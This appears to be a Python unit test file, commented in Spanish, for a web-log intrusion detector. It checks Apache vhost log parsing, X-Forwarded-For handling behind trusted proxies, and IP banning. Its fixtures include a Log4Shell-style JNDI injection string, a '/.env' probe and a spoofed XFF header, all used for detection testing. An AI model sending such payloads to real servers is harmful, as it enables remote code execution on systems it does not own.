"""Registros web: formato vhost_combined de Apache y clientes detrás de un proxy (X-Forwarded-For)."""
from __future__ import annotations

import unittest
import unittest.mock as m

from helpers import Env
from sentinel import weblogs

FIN = '[01/Nov/2026:15:00:00 -0300] "GET /.env HTTP/1.1" 404 512 "-" "Mozilla/5.0"'


class VhostTests(unittest.TestCase):
    def test_vhost_combined_de_apache(self):
        for linea, ip in ((f"ejemplo.cl:443 203.0.113.9 - - {FIN}", "203.0.113.9"), (f"www.ejemplo.cl:80 2001:db8::7 - - {FIN}", "2001:db8::7"),
                          (f"[::1]:80 203.0.113.9 - - {FIN}", "203.0.113.9"), (f"203.0.113.9 - - {FIN}", "203.0.113.9")):
            r = weblogs.parse(linea)
            self.assertIsNotNone(r, linea); self.assertEqual(r["ip"], ip); self.assertEqual(r["path"], "/.env")

    def test_una_ipv6_al_principio_no_se_toma_por_vhost(self):
        self.assertEqual(weblogs.parse(f"2001:db8::1 - - {FIN}")["ip"], "2001:db8::1")
        self.assertEqual(weblogs.parse(f"fe80::1:80 - - {FIN}")["ip"], "fe80::1:80")

    def test_vhost_ataque_se_detecta(self):
        e = Env()
        try:
            baneadas = []
            banner = m.Mock(); banner.ban = lambda ip, why, *a, **k: baneadas.append(ip)
            w = weblogs.WebWatch(e.cfg, e.alerter, e.allow, banner)
            self.assertEqual(w.feed('ejemplo.cl:443 203.0.113.9 - - [01/Nov/2026:15:00:00 -0300] "GET /?x=${jndi:ldap://x/a} HTTP/1.1" 400 5 "-" "ua"'), ["web_rce"])
            self.assertEqual(baneadas, ["203.0.113.9"])
        finally:
            e.close()


RCE = '[01/Nov/2026:15:00:00 -0300] "GET /?x=${jndi:ldap://x/a} HTTP/1.1" 400 5 "-" "Mozilla/5.0"'


class ProxyTests(unittest.TestCase):
    def vigilante(self, proxies=""):
        self.e = Env(extra=f"[weblog]\nproxies = {proxies}")
        self.baneadas = []
        banner = m.Mock(); banner.ban = lambda ip, why, *a, **k: self.baneadas.append(ip)
        return weblogs.WebWatch(self.e.cfg, self.e.alerter, self.e.allow, banner)

    def tearDown(self):
        if getattr(self, "e", None):
            self.e.close()

    def test_loopback_no_declarado_avisa_pero_no_bloquea(self):
        w = self.vigilante()
        self.assertEqual(w.feed(f'127.0.0.1 - - {RCE} "203.0.113.9"'), ["web_rce"])
        self.assertEqual(self.baneadas, [])
        ev = [x for x in self.e.events() if x["kind"] == "web_rce"][0]
        self.assertIn("203.0.113.9", ev["msg"]); self.assertIn("proxy local 127.0.0.1", ev["msg"]); self.assertIn("no se bloquea", ev["msg"])
        w.feed(f'::1 - - {RCE} "203.0.113.10"'); self.assertEqual(self.baneadas, [])

    def test_loopback_declarado_avisa_y_bloquea_al_cliente_real(self):
        w = self.vigilante("127.0.0.1")
        self.assertEqual(w.feed(f'127.0.0.1 - - {RCE} "203.0.113.9"'), ["web_rce"])
        self.assertEqual(self.baneadas, ["203.0.113.9"])
        ev = [x for x in self.e.events() if x["kind"] == "web_rce"][0]
        self.assertIn("203.0.113.9", ev["msg"]); self.assertNotIn("no se bloquea", ev["msg"])

    def test_loopback_sin_xff_se_sigue_saltando(self):
        w = self.vigilante()
        self.assertEqual(w.feed(f"127.0.0.1 - - {RCE}"), [])
        self.assertEqual(w.feed(f'127.0.0.1 - - {RCE} "-"'), [])
        self.assertEqual(self.baneadas, [])

    def test_cliente_es_la_ultima_ip_que_no_es_proxy_de_confianza(self):
        w = self.vigilante("173.245.48.0/20, 10.1.1.1")
        # el visitante pone «8.8.8.8» al principio para engañar; Cloudflare agrega al cliente real y el proxy interno la última
        self.assertEqual(w.feed(f'173.245.48.5 - - {RCE} "8.8.8.8, 203.0.113.9, 173.245.48.7, 10.1.1.1"'), ["web_rce"])
        self.assertEqual(self.baneadas, ["203.0.113.9"])

    def test_proxy_de_la_lista_sin_xff_no_se_culpa_ni_se_bloquea(self):
        w = self.vigilante("173.245.48.0/20")
        self.assertEqual(w.feed(f"173.245.48.5 - - {RCE}"), [])
        self.assertEqual(w.feed(f'173.245.48.5 - - {RCE} "173.245.48.9"'), [])        # solo proxies en la lista
        self.assertEqual(self.baneadas, [])

    def test_xff_de_un_origen_que_no_es_proxy_se_ignora(self):
        w = self.vigilante("173.245.48.0/20")
        self.assertEqual(w.feed(f'198.51.100.4 - - {RCE} "8.8.8.8"'), ["web_rce"])        # nadie de confianza lo puso: vale la IP de la conexión
        self.assertEqual(self.baneadas, ["198.51.100.4"])

    def test_xff_con_puerto_ipv6_y_basura(self):
        self.assertEqual(weblogs.parse(f'127.0.0.1 - - {RCE} "203.0.113.9:5555"')["xff"], ["203.0.113.9"])
        self.assertEqual(weblogs.parse(f'127.0.0.1 - - {RCE} "[2001:db8::7]:99, 10.0.0.1"')["xff"], ["2001:db8::7", "10.0.0.1"])
        self.assertEqual(weblogs.parse(f'127.0.0.1 - - {RCE} "unknown"')["xff"], [])
        self.assertEqual(weblogs.parse(f"127.0.0.1 - - {RCE}")["xff"], [])

    def test_proxies_mal_escritos_no_tumban_la_vigilancia(self):
        w = self.vigilante("no-es-una-ip, 10.0.0.0/8")
        self.assertEqual(len(w.proxies), 1)

    def test_nunca_se_bloquea_un_proxy_aunque_llegue_a_alertar(self):
        w = self.vigilante("173.245.48.0/20")
        w._alert({"ip": "173.245.48.5", "method": "GET", "raw": "/", "status": 400}, "web_rce", 1)
        self.assertEqual(self.baneadas, [])


if __name__ == "__main__":
    unittest.main()
